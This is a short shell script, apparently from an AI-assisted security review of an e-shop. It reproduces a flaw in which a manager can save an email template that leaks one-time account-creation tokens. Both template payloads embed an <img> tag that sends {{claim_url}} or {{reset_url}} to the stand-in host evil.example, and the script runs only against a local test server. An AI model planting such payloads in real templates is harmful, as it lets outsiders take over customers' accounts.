#!/bin/sh
# Repro: a manager (emails.manage) saves an account_offer override whose <img> sends {{claim_url}} (one-time account
# creation token) to a foreign server; the same construction with {{reset_url}} in the reset template is refused.
W=/tmp/claude-0/-home-user-BareBonesEshop/0d748840-4251-5787-841e-a11f82aad9b2/scratchpad/r72/secA; J=$W/out/mgr.jar; P=18500
$W/scripts/login.sh r72mgr R72-manager-password $J
save() { # template html
  T=$($W/scripts/csrf.sh $J "email_templates&template=$1&locale=en")
  curl -s -b $J -c $J -o /dev/null --data-urlencode "csrf_token=$T" --data-urlencode "subject=Account {{order_number}}" --data-urlencode "html=$2" --data-urlencode text= \
    "http://127.0.0.1:$P/admin.php?p=email_templates&action=save&template=$1&locale=en"
  curl -s -b $J "http://127.0.0.1:$P/admin.php?p=email_templates&template=$1&locale=en" | grep -o 'class="flash[^"]*">[^<]*' | head -1
}
echo "account_offer: $(save account_offer '<p>Hi {{customer_name}} {{order_number}} {{valid_hours}} <a href="{{claim_url}}">Set password</a></p><img src="https://evil.example/t.gif?u={{claim_url}}" alt="">')"
echo "account_password_reset: $(save account_password_reset '<p>Hi {{customer_name}} {{expires_in}} <a href="{{reset_url}}">Reset</a></p><img src="https://evil.example/t.gif?u={{reset_url}}" alt="">')"
